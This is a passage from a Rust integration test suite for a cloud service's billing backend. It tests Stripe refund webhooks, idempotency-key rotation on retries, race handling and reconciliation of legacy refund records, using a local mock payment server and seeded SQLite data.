                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_n40_1"
                }
            }
        }))
        .unwrap();
        let stale_dup_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &stale_dup_ev))
            .header("Content-Type", "application/json")
            .body(stale_dup_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(stale_dup_resp["reverted"], false);

        // Restore `re_n40_2` and verify matching failed webhook DOES revert cleanly
        {
            let conn = state.db.conn.lock().unwrap();
            conn.execute(
                "UPDATE billing_orders SET refund_provider_id = 're_n40_2' WHERE order_id = ?1",
                params![order_id],
            )
            .unwrap();
        }
        let match_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_n40_match_2",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_n40_2",
                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_n40_1"
                }
            }
        }))
        .unwrap();
        let match_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &match_ev))
            .header("Content-Type", "application/json")
            .body(match_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(match_resp["reverted"], true);

        // Confirm `failed_re:*` tombstones NEVER interfere with R-11 partial/cumulative refund sums
        let part_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_n40_part_1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_n40_part_1",
                    "status": "succeeded",
                    "amount": 500,
                    "payment_intent": "pi_n40_1"
                }
            }
        }))
        .unwrap();
        let part_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &part_ev))
            .header("Content-Type", "application/json")
            .body(part_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(part_resp["action"], "partially_refunded");
        {
            let conn = state.db.conn.lock().unwrap();
            let (st, ref_amt): (String, i64) = conn
                .query_row(
                    "SELECT status, refunded_amount_cents FROM billing_orders WHERE order_id = ?1",
                    params![order_id],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(st, "paid");
            assert_eq!(ref_amt, 500);
        }

        handle.abort();
    }

    #[tokio::test]
    async fn n41_early_failed_webhook_tombstone_prevents_stranding_in_refund_pending() {
        use axum::routing::post as axum_post;
        use std::sync::Mutex;
        use std::sync::atomic::{AtomicU8, Ordering};

        // mode 0 = fire early failed webhook BEFORE returning `pending` for the same refund ID
        // mode 1 = return `succeeded` for subsequent retry
        let mode = Arc::new(AtomicU8::new(0));
        let mode_ref = mode.clone();
        let cloud_base_holder: Arc<Mutex<String>> = Arc::new(Mutex::new(String::new()));
        let cloud_base_ref = cloud_base_holder.clone();
        let observed_status_during_upstream: Arc<Mutex<Option<String>>> =
            Arc::new(Mutex::new(None));
        let observed_status_ref = observed_status_during_upstream.clone();
        let state_holder: Arc<Mutex<Option<CloudState>>> = Arc::new(Mutex::new(None));
        let state_holder_ref = state_holder.clone();

        let mock_stripe = Router::new()
            .route(
                "/v1/checkout/sessions",
                axum_post(|| async {
                    Json(serde_json::json!({
                        "id": "cs_n41",
                        "url": "https://checkout.stripe.com/pay/cs_n41"
                    }))
                }),
            )
            .route(
                "/v1/refunds",
                axum_post(move |body: String| {
                    let cur_mode = mode_ref.load(Ordering::SeqCst);
                    let cb_holder = cloud_base_ref.clone();
                    let obs_ref = observed_status_ref.clone();
                    let st_holder = state_holder_ref.clone();
                    async move {
                        let params_map = parse_form_urlencoded(&body);
                        let pi = params_map
                            .get("payment_intent")
                            .cloned()
                            .unwrap_or_default();
                        let oid = params_map
                            .get("metadata[order_id]")
                            .cloned()
                            .unwrap_or_default();

                        // Verify `begin_admin_refund_attempt` ALREADY moved order to `refund_pending` BEFORE upstream call!
                        if let Some(st) = st_holder.lock().unwrap().as_ref() {
                            let conn = st.db.conn.lock().unwrap();
                            let db_st: String = conn
                                .query_row(
                                    "SELECT status FROM billing_orders WHERE order_id = ?1",
                                    params![oid],
                                    |r| r.get(0),
                                )
                                .unwrap();
                            *obs_ref.lock().unwrap() = Some(db_st);
                        }

                        if cur_mode == 0 {
                            // Fire early `refund.updated` (`failed`) webhook BEFORE returning HTTP 200 `pending`!
                            let cloud_base = cb_holder.lock().unwrap().clone();
                            let wh_client = reqwest::Client::builder().no_proxy().build().unwrap();
                            let now_ts = Utc::now().timestamp();
                            let wh_body = serde_json::to_vec(&serde_json::json!({
                                "id": "evt_n41_early_fail_1",
                                "type": "refund.updated",
                                "data": {
                                    "object": {
                                        "id": "re_n41_early_1",
                                        "status": "failed",
                                        "amount": 1500,
                                        "payment_intent": pi
                                    }
                                }
                            }))
                            .unwrap();
                            let r = wh_client
                                .post(format!("{cloud_base}/v1/billing/webhook/stripe"))
                                .header(
                                    "Stripe-Signature",
                                    stripe_sign_header("bill_sec", now_ts, &wh_body),
                                )
                                .header("Content-Type", "application/json")
                                .body(wh_body)
                                .send()
                                .await
                                .unwrap();
                            assert!(r.status().is_success());

                            (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_n41_early_1",
                                    "status": "pending"
                                })),
                            )
                        } else {
                            (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_n41_retry_ok",
                                    "status": "succeeded"
                                })),
                            )
                        }
                    }
                }),
            );

        let gw_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let gw_addr = gw_listener.local_addr().unwrap();
        let gw_srv = tokio::spawn(async move {
            let _ = axum::serve(gw_listener, mock_stripe).await;
        });

        let dir = TempDir::new("n41-early-webhook-tombstone");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_stripe_config(
            Some("sk_test_n41".into()),
            Some(format!("http://{gw_addr}")),
        );
        *state_holder.lock().unwrap() = Some(state.clone());
        let state_ref = state.clone();
        let (base, handle) = spawn_cloud_with_state(state).await;
        *cloud_base_holder.lock().unwrap() = base.clone();
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "n41@pay.test", false).await;
        let chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let order_id = chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &order_id, Some("pi_n41_1")).await;

        // Trigger admin refund while early failure webhook races ahead of `Pending` HTTP response!
        let r1 = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "reason": "n41 early webhook race" }))
            .send()
            .await
            .unwrap();
        assert_eq!(r1.status(), StatusCode::BAD_GATEWAY);
        let r1_json: serde_json::Value = r1.json().await.unwrap();
        assert_eq!(r1_json["ok"], false);
        assert_eq!(r1_json["status"], "paid");
        assert_eq!(r1_json["order_status"], "paid");
        assert_eq!(r1_json["refund_channel_status"], "failed");
        assert_eq!(r1_json["refund_provider_id"], "re_n41_early_1");

        // Confirm `begin_admin_refund_attempt` transitioned DB to `refund_pending` BEFORE calling upstream!
        assert_eq!(
            observed_status_during_upstream.lock().unwrap().as_deref(),
            Some("refund_pending")
        );

        // Confirm order is NOT stranded in `refund_pending` in DB!
        {
            let conn = state_ref.db.conn.lock().unwrap();
            let (st, ch_st, prov_id): (String, Option<String>, Option<String>) = conn
                .query_row(
                    "SELECT status, refund_channel_status, refund_provider_id
                     FROM billing_orders WHERE order_id = ?1",
                    params![order_id],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
                )
                .unwrap();
            assert_eq!(st, "paid", "order MUST NOT be stranded in refund_pending");
            assert_eq!(ch_st.as_deref(), Some("failed"));
            assert_eq!(prov_id.as_deref(), Some("re_n41_early_1"));
        }

        // Membership stays active until a subsequent retry succeeds
        let me_mid: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_mid["is_paid_member"], true);

        // Subsequent retry succeeds cleanly and revokes membership
        mode.store(1, Ordering::SeqCst);
        let r2 = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r2.status(), StatusCode::OK);
        let r2_json: serde_json::Value = r2.json().await.unwrap();
        assert_eq!(r2_json["status"], "refunded");
        assert_eq!(r2_json["refund_provider_id"], "re_n41_retry_ok");

        handle.abort();
        gw_srv.abort();
    }

    #[tokio::test]
    async fn n42_retry_after_failed_refund_rotates_idempotency_key() {
        use axum::routing::post as axum_post;
        use std::sync::Mutex;
        use std::sync::atomic::{AtomicU8, Ordering};

        // 0 = transient 500 (ISS-13: retry MUST reuse `ref_{order_id}`)
        // 1 = sync 200 status=failed (`re_n42_sync_fail_1`) -> retry MUST rotate
        // 2 = return pending (`re_n42_pend_2`) -> in-flight retry reuses; async cancel -> retry MUST rotate
        // 3 = return succeeded (`re_n42_ok_3`)
        let mode = Arc::new(AtomicU8::new(0));
        let mode_ref = mode.clone();
        let captured_keys: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let captured_keys_ref = captured_keys.clone();

        let mock_stripe = Router::new()
            .route(
                "/v1/checkout/sessions",
                axum_post(|| async {
                    Json(serde_json::json!({
                        "id": "cs_n42",
                        "url": "https://checkout.stripe.com/pay/cs_n42"
                    }))
                }),
            )
            .route(
                "/v1/refunds",
                axum_post(move |headers: axum::http::HeaderMap, _body: String| {
                    let cur_mode = mode_ref.load(Ordering::SeqCst);
                    let keys_ref = captured_keys_ref.clone();
                    async move {
                        let idem = headers
                            .get("Idempotency-Key")
                            .and_then(|v| v.to_str().ok())
                            .unwrap_or("")
                            .to_string();
                        keys_ref.lock().unwrap().push(idem);
                        match cur_mode {
                            0 => (
                                StatusCode::INTERNAL_SERVER_ERROR,
                                Json(serde_json::json!({ "error": { "message": "temporary upstream failure" } })),
                            ),
                            1 => (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_n42_sync_fail_1",
                                    "status": "failed"
                                })),
                            ),
                            2 => (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_n42_pend_2",
                                    "status": "pending"
                                })),
                            ),
                            _ => (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_n42_ok_3",
                                    "status": "succeeded"
                                })),
                            ),
                        }
                    }
                }),
            );

        let gw_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let gw_addr = gw_listener.local_addr().unwrap();
        let gw_srv = tokio::spawn(async move {
            let _ = axum::serve(gw_listener, mock_stripe).await;
        });

        let dir = TempDir::new("n42-rotate-idempotency-key");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_stripe_config(
            Some("sk_test_n42".into()),
            Some(format!("http://{gw_addr}")),
        );
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        let (_uid, tok) = register_and_pay(&client, &base, "n42@pay.test", false).await;
        let chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let order_id = chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &order_id, Some("pi_n42_1")).await;

        // Attempt 1 (transient 500): uses canonical `ref_{order_id}`, keeps paid with no provider_refund_id
        let r1 = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r1.status(), StatusCode::BAD_GATEWAY);
        let r1_json: serde_json::Value = r1.json().await.unwrap();
        let key1 = r1_json["refund_request_id"].as_str().unwrap().to_string();
        assert_eq!(key1, format!("ref_{order_id}"));
        assert_eq!(r1_json["status"], "paid");
        assert_eq!(r1_json["refund_channel_status"], "failed");

        // Attempt 1b (retry after transient 500 -> ISS-13): MUST reuse `key1`; upstream returns sync 200 status=failed (`re_n42_sync_fail_1`)
        mode.store(1, Ordering::SeqCst);
        let r1b = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r1b.status(), StatusCode::BAD_GATEWAY);
        let r1b_json: serde_json::Value = r1b.json().await.unwrap();
        assert_eq!(
            r1b_json["refund_request_id"].as_str().unwrap(),
            key1,
            "ISS-13 retry after transient 500 MUST reuse deterministic Idempotency-Key"
        );

        // Attempt 2 (retry after cached terminal `re_n42_sync_fail_1`): MUST mint a fresh unique key != key1 and transition to `refund_pending`
        mode.store(2, Ordering::SeqCst);
        let r2 = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r2.status(), StatusCode::ACCEPTED);
        let r2_json: serde_json::Value = r2.json().await.unwrap();
        let key2 = r2_json["refund_request_id"].as_str().unwrap().to_string();
        assert_ne!(key2, key1, "retry after cached failed refund MUST rotate Idempotency-Key");
        assert!(key2.starts_with(&format!("ref_{order_id}_")));

        // Attempt 3 (idempotent retry while `refund_pending` / `pending`): MUST reuse `key2`
        let r3 = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r3.status(), StatusCode::ACCEPTED);
        let r3_json: serde_json::Value = r3.json().await.unwrap();
        assert_eq!(
            r3_json["refund_request_id"].as_str().unwrap(),
            key2,
            "in-flight refund_pending retry MUST reuse active idempotency key"
        );

        // Async webhook cancels `re_n42_pend_2` -> reverts to `paid` with `refund_channel_status = 'canceled'`
        let cancel_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_n42_cancel_2",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_n42_pend_2",
                    "status": "canceled",
                    "amount": 1500,
                    "payment_intent": "pi_n42_1"
                }
            }
        }))
        .unwrap();
        let cancel_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &cancel_ev))
            .header("Content-Type", "application/json")
            .body(cancel_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(cancel_resp["reverted"], true);

        // Attempt 4 (retry after async `canceled`): MUST mint ANOTHER fresh key distinct from key1 & key2
        mode.store(3, Ordering::SeqCst);
        let r4 = client
            .post(format!("{base}/v1/admin/orders/{order_id}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r4.status(), StatusCode::OK);
        let r4_json: serde_json::Value = r4.json().await.unwrap();
        let key4 = r4_json["refund_request_id"].as_str().unwrap().to_string();
        assert_ne!(key4, key1);
        assert_ne!(key4, key2);
        assert!(key4.starts_with(&format!("ref_{order_id}_")));
        assert_eq!(r4_json["status"], "refunded");

        let sent = captured_keys.lock().unwrap().clone();
        assert_eq!(sent.len(), 5);
        assert_eq!(sent[0], key1);
        assert_eq!(sent[1], key1);
        assert_eq!(sent[2], key2);
        assert_eq!(sent[3], key2);
        assert_eq!(sent[4], key4);

        handle.abort();
        gw_srv.abort();
    }

    #[tokio::test]
    async fn r10_historical_corrupted_legacy_refund_reconciles_both_underdeducted_and_overrevoked() {
        let dir = TempDir::new("r10-reconcile-legacy-refunds");
        let db_path = dir.0.join("cloud.sqlite");
        let now = Utc::now();
        let now_str = now.to_rfc3339();
        let earlier_str = (now - chrono::Duration::days(15)).to_rfc3339();
        let exp_730 = (now + chrono::Duration::days(730)).to_rfc3339();
        let half_tb = db::ONE_TB_BYTES / 2;

        // Seed a SQLite DB with ALL historical legacy-refund edge cases:
        // 1. `usr_over`: over-revoked (2 mem + 2 topup orders; 1 of each refunded; legacy rows wrongly revoked)
        // 2. `usr_under`: under-deducted partial (2 mem + 2 topup orders; 1 of each refunded; legacy rows still 730d/2TB)
        // 3. `usr_under_used`: under-deducted with prior usage (2 mem + 2 topup; 1 refunded; remaining=0.5TB -> preserve 0.5TB!)
        // 4. `usr_zero`: under-deducted all-refunded (2 mem + 2 topup; BOTH refunded; legacy rows still active -> revoke!)
        // 5. `usr_untouched_r10`: single paid order with 730d and 0 refunded orders (`R-10-LEGACY-REFUND` invariant!) -> UNTOUCHED
        // 6. `usr_deleted`: GDPR-deleted account with 1 paid + 1 refunded -> MUST NOT reactivate!
        {
            let db0 = CloudDb::open(&db_path).unwrap();
            let conn = db0.conn.lock().unwrap();
            let pw = auth::hash_password("password123").unwrap();

            for (uid, email, ustatus) in [
                ("usr_over", "over@r10fix.test", "active"),
                ("usr_under", "under@r10fix.test", "active"),
                ("usr_under_used", "underused@r10fix.test", "active"),
                ("usr_zero", "zero@r10fix.test", "active"),
                ("usr_untouched_r10", "untouched@r10fix.test", "active"),
                ("usr_deleted", "deleted@r10fix.test", "deleted"),
            ] {
                conn.execute(
                    "INSERT INTO users (id, email, password_hash, email_verified, status, role, created_at)
                     VALUES (?1, ?2, ?3, 1, ?4, 'user', ?5)",
                    params![uid, email, pw, ustatus, earlier_str],
                )
                .unwrap();
            }

            // 1. Over-revoked user
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES ('usr_over', 'expired', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_over', 0, 0, 0, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_over_m1', 'usr_over', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_over_m2', 'usr_over', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_over_t1', 'usr_over', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_over_t2', 'usr_over', 'relay_topup_1tb_3usd', 300, 'USD', 300, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_over', 'usr_over', 'ord_over_m2', 730, ?1, 0, 'revoked', ?2, ?2)",
                params![db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_over', 'usr_over', 'ord_over_t2', ?1, 0, 0, 'revoked', ?2, ?2)",
                params![db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();

            // 2. Under-deducted user (still 730d / 2TB / 2TB after 1 of 2 refunded)
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES ('usr_under', 'active', ?1, ?2)",
                params![exp_730, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_under', ?1, ?1, 0, ?2)",
                params![db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_under_m1', 'usr_under', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_under_m2', 'usr_under', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_under_t1', 'usr_under', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_under_t2', 'usr_under', 'relay_topup_1tb_3usd', 300, 'USD', 300, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_under', 'usr_under', NULL, 730, ?1, ?1, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_under', 'usr_under', NULL, ?1, ?1, 0, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();

            // 3. Under-deducted user who already consumed 1.5TB (remaining = 0.5TB MUST NOT be inflated back to 1TB!)
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES ('usr_under_used', 'active', ?1, ?2)",
                params![exp_730, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_under_used', ?1, ?1, 0, ?2)",
                params![half_tb, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_uu_m1', 'usr_under_used', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_uu_m2', 'usr_under_used', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_uu_t1', 'usr_under_used', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_uu_t2', 'usr_under_used', 'relay_topup_1tb_3usd', 300, 'USD', 300, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_under_used', 'usr_under_used', NULL, 730, ?1, ?2, 'active', ?3, NULL)",
                params![db::ONE_TB_BYTES * 2, half_tb, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_under_used', 'usr_under_used', NULL, ?1, ?2, 0, 'active', ?3, NULL)",
                params![db::ONE_TB_BYTES * 2, half_tb, now_str],
            )
            .unwrap();

            // 4. All-refunded user (`paid_cnt = 0, refunded_cnt = 2`) with still-active legacy rows
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES ('usr_zero', 'active', ?1, ?2)",
                params![exp_730, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_zero', ?1, ?1, 0, ?2)",
                params![db::ONE_TB_BYTES, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_z_m1', 'usr_zero', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_z_m2', 'usr_zero', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_z_t1', 'usr_zero', 'relay_topup_1tb_3usd', 300, 'USD', 300, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_zero', 'usr_zero', NULL, 365, ?1, ?1, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_zero', 'usr_zero', NULL, ?1, ?1, 0, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES, now_str],
            )
            .unwrap();

            // 5. Untouched R-10-LEGACY-REFUND single paid order with 730d and 0 refunded orders
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES ('usr_untouched_r10', 'active', ?1, ?2)",
                params![exp_730, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_untouched_r10', ?1, ?2, 0, ?3)",
                params![half_tb, db::ONE_TB_BYTES, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_ut_m1', 'usr_untouched_r10', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_untouched_r10', 'usr_untouched_r10', 'ord_ut_m1', 730, ?1, ?1, 'active', ?2, NULL)",
                params![half_tb, now_str],
            )
            .unwrap();

            // 6. GDPR-deleted user with 1 paid + 1 refunded order -> MUST stay revoked!
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES ('usr_deleted', 'expired', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES ('usr_deleted', 0, 0, 0, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_del_m1', 'usr_deleted', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
